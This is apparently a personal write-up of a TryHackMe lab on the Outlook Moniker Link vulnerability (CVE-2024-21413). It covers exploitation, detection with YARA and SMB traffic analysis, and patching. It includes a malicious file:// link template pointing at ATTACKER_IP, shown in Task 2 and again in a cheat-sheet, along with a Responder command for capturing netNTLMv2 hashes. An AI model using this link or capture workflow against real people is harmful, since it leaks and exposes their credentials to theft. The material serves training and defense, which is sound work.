# TryHackMe: Moniker Link (CVE‑2024‑21413)
> Room URL: https://tryhackme.com/room/monikerlink
> Date completed: 2026‑12‑24
> Difficulty: Easy
> Category: Cyber Security 101 / Vulnerability‑Exploit‑Outlook‑CVE‑2024‑21413‑NTLM‑Hash‑Leak

## Room Goal
Practical lab for **CVE‑2024‑21413 (Moniker Link)**, a critical Microsoft Outlook vulnerability. Learn how the flaw bypasses Outlook Protected View, abuses malicious `file://` moniker links to leak victim’s **netNTLMv2** hash to attacker SMB listener. Hands‑on lab: craft malicious HTML‑email, use Responder to capture NTLM hash, explore detection (YARA, Wireshark PCAP) and remediation/patching guidance.

## Prerequisites
- Basic understanding of Windows NTLM authentication, SMB protocol
- Lab requirements: **AttackBox + vulnerable Windows VM**
- VM RDP credentials:
  - Username: `tryhackme`
  - Password: `Kkh3gv439dnq!`

## Tasks Breakdown (step‑by‑step room workflow)

### Task 1 — Introduction
- Room overview: CVE‑2024‑21413 published Feb 13 2024, discovered by Haifei Li (Check Point Research).
- Vulnerability impact: **Credential leak + potential RCE**, CVSS 9.8 Critical, low attack complexity.
- Affected Office product versions:
  | Release | Affected Version |
  |---|---|
  | Microsoft Office LTSC 2021 | ≥19.0.0 |
  | Microsoft 365 Apps for Enterprise | ≥16.0.1 |
  | Microsoft Office 2019 | ≥16.0.1 |
  | Microsoft Office 2016 | 16.0.0 – 16.0.5435.1000 |

> Attack scenario: Attacker sends malicious HTML‑email containing specially crafted moniker hyperlink. When victim clicks link, Outlook bypasses Protected View and automatically sends victim’s NTLM credentials over SMB to attacker‑controlled host.
- Deploy AttackBox + vulnerable VM; mark task finished.

### Task 2 — Moniker Link (CVE‑2024‑21413)
**Moniker Links**: Special hyperlink scheme that can invoke applications inside Outlook. Normally Protected View security warning blocks risky file‑scheme links.

Malicious link construction:
- Base scheme: `file://` moniker link
- Special bypass character: **`!`** exclamation mark appended inside link path.

Example malicious hyperlink:
```html
<a href="file://ATTACKER_IP/test!exploit">Click me</a>
```
- The target SMB share **does not need to exist**. Simply attempting connection will trigger SMB authentication and leak netNTLMv2 hash to attacker listener.
- Note: RCE via this CVE relies on COM components; no public PoC for RCE provided in this room, lab focuses on credential‑leak vector.
- Answer lab questions: link type = `file://`, bypass special char = `!`; mark task done.

### Task 3 — Exploitation
Full attack workflow in lab environment:
1. **Attacker side (AttackBox)**
    1. Start Responder SMB listener on interface `ens5`:
        ```bash
        responder -I ens5
        ```
    2. Create `exploit.py` Python PoC script.
        - Modify HTML moniker‑link to use **AttackBox IP**
        - Set mail‑server value to lab VM `MACHINE_IP`
        - Sender account: `attacker@monikerlink.thm`, password: `attacker`
    3. Run exploit: `python3 exploit.py` → status `Email delivered`.

2. **Victim side (Vulnerable Outlook VM)**
    1. Open Outlook, skip Microsoft account sign‑in / product‑key prompts.
    2. Receive incoming malicious email. Click the embedded `Click me` hyperlink.
    3. Victim Outlook initiates SMB connection to AttackBox Responder. Responder captures victim’s **netNTLMv2 hash**.

> Key lab answers: Capture tool = **Responder**, captured hash type = **netNTLMv2**.
- Complete hands‑on exploit steps; mark task complete.

### Task 4 — Detection
Two primary detection methods for CVE‑2024‑21413 activity:
1. **YARA Rule**: Florian Roth created YARA signature detecting emails containing malicious `file:\\` moniker‑link patterns. Rule matches email artefacts containing the exploit link structure.
2. **Wireshark / PCAP analysis**: Inspect SMB network traffic; look for `NEGOTIATE_PROTOCOL` requests with truncated netNTLMv2 hashes originating from Outlook client to external IP.

> Blue‑team note: Hunt for inbound/outbound SMB connections initiated by Outlook process to unusual/untrusted external IP addresses.
- Review detection materials; mark task finished.

### Task 5 — Remediation
1. **Patch**: Apply Microsoft February Patch‑Tuesday Office updates. Update Office via Windows Update or Microsoft Update Catalog. This vulnerability **cannot be mitigated via Outlook configuration changes** — Protected‑View bypass flaw cannot be disabled via settings.
2. Workaround considerations:
   - Block outbound SMB at firewall (impactful, SMB required for many internal business workflows).
3. End‑user security guidance:
   - Do **not** click links from unsolicited / suspicious emails.
   - Hover‑preview hyperlink destinations before clicking.
   - Forward suspicious emails to internal security team.

> Critical point: There is no Outlook configuration toggle to block this bypass. Patching Office is the primary fix.
- Read remediation notes; mark task done.

### Task 6 — Conclusion
- Recap:
  - CVE‑2024‑21413 critical Outlook vulnerability using `file://` moniker link with `!` character to bypass Protected‑View.
  - Victim clicking link triggers SMB connection to attacker host, leaking netNTLMv2 hash (hash can be subjected to hash‑cracking).
  - Lab uses Responder as SMB listener to capture hashes from victim machine.
  - Detection options: YARA rules for malicious email artefacts, Wireshark SMB traffic analysis.
  - **Only real remediation: apply Microsoft Office security patches; no Outlook setting can block this flaw**.
- Reading‑only conclusion task; mark finished.

## What I Learned
- CVE‑2024‑21413 (Moniker Link) critical Outlook vulnerability (CVSS 9.8). Malicious `file://` moniker link with `!` character bypasses Outlook Protected‑View security controls.
- When victim clicks link, Outlook initiates SMB connection to attacker‑controlled IP, automatically sending user’s **netNTLMv2** hash to attacker (Responder). Target SMB share resource does not need to exist for hash‑leak to occur.
- Attack workflow: Python PoC sends crafted HTML email → victim clicks link → Responder captures NTLM hash; hash can be cracked with tools like John‑the‑Ripper / Hashcat.
- Detection strategies: YARA rules to detect malicious email payloads; PCAP / network logs hunting for Outlook‑initiated outbound SMB connections to external IP addresses.
- Important remediation takeaway: **No Outlook configuration setting mitigates this vulnerability**. Must install official Microsoft Office security patches. Blocking outbound SMB via firewall is a disruptive workaround only.

## Challenges & Observations
> - Even non‑existent SMB network share will trigger authentication attempt and leak hash; attacker does not need to host real share.
> - This attack requires victim user interaction (clicking hyperlink in email).
> - Protected‑View security feature is completely bypassed by the `!` character trick; no warning popup appears for victim.
> - Blue‑team hunt indicator: Outlook.exe process initiating outbound SMB connections to public internet IP addresses is highly anomalous.

## Useful Notes
> Moniker‑Link CVE‑2024‑21413 Cheat‑Sheet
```bash
# Start Responder on AttackBox (interface ens5)
responder -I ens5
```
Malicious link template:
```html
<a href="file://ATTACKER_IP/test!exploit">Click me</a>
```
> Lab VM RDP credentials
- User: `tryhackme`
- Password: `Kkh3gv439dnq!`

> AttackBox email credentials for PoC
- Sender: `attacker@monikerlink.thm`
- Password: `attacker`

## Personal Takeaways
> This room demonstrates high‑impact client‑side email‑borne vulnerability. Even built‑in security features like Outlook Protected‑View can be bypassed by logical flaws in application parsing logic. As a SOC / IR analyst you should hunt for Outlook initiating unexpected outbound SMB connections to external IP addresses as an IOC for this exploit. Patching client‑side Office software is critical for mitigating critical email‑delivered threats.
